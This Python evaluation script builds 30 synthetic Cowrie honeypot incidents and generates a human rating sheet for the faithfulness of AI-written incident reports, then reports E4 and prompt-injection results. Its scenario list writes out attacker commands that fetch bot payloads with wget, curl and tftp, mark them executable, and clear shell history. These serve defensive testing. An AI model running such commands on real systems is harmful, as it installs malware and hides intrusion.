"""E4 Narrative Faithfulness Rating Sheet & Unsupported-Claim Calculator.

Generates a 30-incident human faithfulness rating sheet from deterministic
synthetic Cowrie scenarios (``eval/e4_ratings_template.csv``), computes
unsupported-claim rate from rated rows without ever fabricating human ratings,
and writes ``reports/e4_e5_llm_eval.md`` combining E4 + E5 results.
"""

from __future__ import annotations

import argparse
import csv
import json
from datetime import datetime, timezone
from pathlib import Path
from typing import Any

from app.ingest_cowrie import parse_line
from app.llm_guard import build_llm_from_env
from app.pipeline import run_pipeline

ROOT = Path(__file__).resolve().parent.parent
DEFAULT_TEMPLATE_CSV = ROOT / "eval" / "e4_ratings_template.csv"
DEFAULT_COMBINED_MD = ROOT / "reports" / "e4_e5_llm_eval.md"
DEFAULT_E5_JSON = ROOT / "reports" / "e5_injection.json"

TEMPLATE_COLUMNS = [
    "incident_id",
    "data_label",
    "risk_score",
    "risk_label",
    "report_mode",
    "rule_ids",
    "allowed_attck",
    "report_summary",
    "cited_evidence_ids",
    "reviewer_rating",
    "unsupported_claims_count",
    "reviewer_notes",
]


def _generate_30_synthetic_incidents() -> list[dict[str, Any]]:
    """Build 30 reproducible SYNTHETIC incidents covering varied attacker behaviors."""
    scenarios = [
        ("wget http://198.51.100.{ip}/bot.sh -O /tmp/b && chmod +x /tmp/b", "file_drop"),
        ("curl -fsSL http://198.51.100.{ip}/m -o /tmp/m && uname -a", "curl_recon"),
        ("uname -a && whoami && cat /proc/cpuinfo", "recon_only"),
        ("tftp -g -r arm7 198.51.100.{ip} && rm -rf /tmp/arm7", "tftp_clean"),
        ("wget http://198.51.100.{ip}/ldr && history -c", "drop_clean"),
    ]
    incidents: list[dict[str, Any]] = []
    llm = build_llm_from_env()  # Strictly None unless user configured non-none provider

    for idx in range(1, 31):
        octet = 50 + idx
        src_ip = f"198.51.100.{octet}"
        sid = f"e4-sess-{idx:02d}"
        cmd_tpl, tag = scenarios[(idx - 1) % len(scenarios)]
        cmd = cmd_tpl.format(ip=octet)
        base_ts = f"2026-01-12T{idx // 24:02d}:{idx % 60:02d}:00Z"
        ts2 = f"2026-01-12T{idx // 24:02d}:{idx % 60:02d}:02Z"
        ts3 = f"2026-01-12T{idx // 24:02d}:{idx % 60:02d}:04Z"

        raw_lines = [
            {
                "eventid": "cowrie.session.connect",
                "session": sid,
                "src_ip": src_ip,
                "timestamp": base_ts,
            },
            {
                "eventid": "cowrie.login.success",
                "session": sid,
                "src_ip": src_ip,
                "timestamp": ts2,
                "username": "root",
                "password": "admin",
            },
            {
                "eventid": "cowrie.command.input",
                "session": sid,
                "src_ip": src_ip,
                "timestamp": ts3,
                "input": cmd,
            },
        ]
        if idx % 2 == 0:
            raw_lines.append(
                {
                    "eventid": "cowrie.session.file_download",
                    "session": sid,
                    "src_ip": src_ip,
                    "timestamp": f"2026-01-12T{idx // 24:02d}:{idx % 60:02d}:05Z",
                    "url": f"http://{src_ip}/payload_{tag}.bin",
                    "filename": f"payload_{tag}.bin",
                    "shasum": f"{idx:064x}",
                }
            )
        if idx % 3 == 0:
            raw_lines.append(
                {
                    "eventid": "cowrie.command.input",
                    "session": sid,
                    "src_ip": src_ip,
                    "timestamp": f"2026-01-12T{idx // 24:02d}:{idx % 60:02d}:06Z",
                    "input": f"./payload_{tag}.bin",
                }
            )

        events = [
            ev
            for item in raw_lines
            if (ev := parse_line(json.dumps(item), sensor_id="eval-e4")) is not None
        ]
        out = run_pipeline(events, llm=llm)
        assert len(out) == 1
        incidents.append(out[0])
    return incidents


def write_rating_sheet(out_csv: Path = DEFAULT_TEMPLATE_CSV) -> Path:
    incidents = _generate_30_synthetic_incidents()
    out_csv.parent.mkdir(parents=True, exist_ok=True)
    with out_csv.open("w", newline="", encoding="utf-8") as fh:
        writer = csv.DictWriter(fh, fieldnames=TEMPLATE_COLUMNS)
        writer.writeheader()
        for inc in incidents:
            rep = inc["report"]
            ev_ids = sorted(
                {eid for f in rep.get("findings", []) for eid in f.get("evidence_ids", [])}
            )
            writer.writerow(
                {
                    "incident_id": inc["id"],
                    "data_label": "SYNTHETIC",
                    "risk_score": inc["risk"]["score"],
                    "risk_label": inc["risk"]["label"],
                    "report_mode": rep.get("mode", "deterministic_fallback"),
                    "rule_ids": ";".join(h["rule_id"] for h in inc["rule_hits"]),
                    "allowed_attck": ";".join(sorted({h["attack_id"] for h in inc["rule_hits"]})),
                    "report_summary": rep.get("summary", ""),
                    "cited_evidence_ids": ";".join(ev_ids),
                    "reviewer_rating": "",
                    "unsupported_claims_count": "",
                    "reviewer_notes": "",
                }
            )
    return out_csv


def compute_unsupported_claim_rate(csv_path: Path) -> dict[str, Any]:
    """Compute E4 faithfulness statistics from a template or analyst-rated CSV."""
    with csv_path.open("r", newline="", encoding="utf-8") as fh:
        rows = list(csv.DictReader(fh))

    rated = [
        r
        for r in rows
        if r.get("reviewer_rating", "").strip() != ""
        or r.get("unsupported_claims_count", "").strip() != ""
    ]
    total_unsupported = 0
    for r in rated:
        raw_cnt = r.get("unsupported_claims_count", "").strip()
        if raw_cnt:
            total_unsupported += int(raw_cnt)

    rate = round(total_unsupported / len(rated), 4) if rated else None
    return {
        "sheet_path": (
            csv_path.relative_to(ROOT).as_posix()
            if csv_path.is_relative_to(ROOT)
            else csv_path.as_posix()
        ),
        "total_incidents": len(rows),
        "rated_incidents": len(rated),
        "total_unsupported_claims": total_unsupported,
        "unsupported_claim_rate": rate,
        "status": "RATED" if rated else "NOT_YET_RATED",
    }


def write_combined_report(
    *,
    ratings_csv: Path = DEFAULT_TEMPLATE_CSV,
    e5_json: Path = DEFAULT_E5_JSON,
    out_md: Path = DEFAULT_COMBINED_MD,
) -> Path:
    e4 = compute_unsupported_claim_rate(ratings_csv)
    e5 = json.loads(e5_json.read_text(encoding="utf-8")) if e5_json.is_file() else None
    generated_utc = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")

    rate_str = (
        f"`{e4['unsupported_claim_rate']:.4f}`"
        if e4["unsupported_claim_rate"] is not None
        else "`NOT_YET_RATED` (0 human ratings filled in sheet)"
    )

    lines = [
        "# ThreatLens AI — E4 Faithfulness & E5 Prompt-Injection LLM Evaluation",
        "",
        "> **SYNTHETIC / OFFLINE GUARDRAIL EVALUATION — tests code, schema checks, and "
        "deterministic fallback without calling external paid LLM APIs.**",
        "",
        f"- **Generated:** {generated_utc}",
        "",
        "## E4: Narrative Faithfulness Rating Sheet",
        "",
        f"- **Rating Sheet:** `{e4['sheet_path']}` (`{e4['total_incidents']}` incidents)",
        f"- **Human-Rated Rows:** `{e4['rated_incidents']}/{e4['total_incidents']}`",
        f"- **Total Unsupported Claims:** `{e4['total_unsupported_claims']}`",
        f"- **Unsupported-Claim Rate:** {rate_str}",
        "- **Instructions for Analysts:** Fill `reviewer_rating` (`pass`/`fail`) and "
        "`unsupported_claims_count` (`>= 0`) for all 30 rows, then re-run "
        "`python -m eval.e4_faithfulness --ratings eval/e4_ratings_template.csv`.",
        "",
        "## E5: Prompt-Injection Evaluation Summary",
        "",
    ]
    if e5:
        lines += [
            f"- **Mode:** `{e5['mode']}`",
            f"- **Total Cases:** `{e5['total_cases']}`",
            f"- **Blocked / Guarded:** `{e5['blocked_cases']}/{e5['total_cases']}`",
            f"- **Attack Successes:** `{e5['attack_successes']}` "
            f"(`{e5['attack_success_rate']:.2%}`)",
            "- **Detailed Report:** `reports/e5_injection.md`",
        ]
    else:
        lines.append("Run `python -m eval.e5_injection` first to populate E5 results.")

    lines += [
        "",
        "## Known Validator Limitation",
        "",
        "The report validator prevents schema violations, disallowed control characters, "
        "unverified evidence IDs, and unverified IOC/ATT&CK tokens, but **cannot detect a "
        "well-formed response that quietly downplays real evidence**. Therefore deterministic "
        "severity/risk scores, rule hits, and injection flags remain computed purely in code.",
        "",
    ]
    out_md.parent.mkdir(parents=True, exist_ok=True)
    out_md.write_text("\n".join(lines), encoding="utf-8")
    return out_md


def main() -> int:
    parser = argparse.ArgumentParser(description="E4 faithfulness rating sheet & calculator")
    parser.add_argument(
        "--ratings",
        type=Path,
        default=DEFAULT_TEMPLATE_CSV,
        help="Path to CSV rating sheet (generates 30-row template if missing/default)",
    )
    parser.add_argument(
        "--regenerate-template",
        action="store_true",
        help="Regenerate eval/e4_ratings_template.csv from the 30 synthetic incidents",
    )
    args = parser.parse_args()

    if args.regenerate_template or args.ratings == DEFAULT_TEMPLATE_CSV:
        write_rating_sheet(args.ratings)

    write_combined_report(ratings_csv=args.ratings)
    metrics = compute_unsupported_claim_rate(args.ratings)
    print(json.dumps(metrics))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
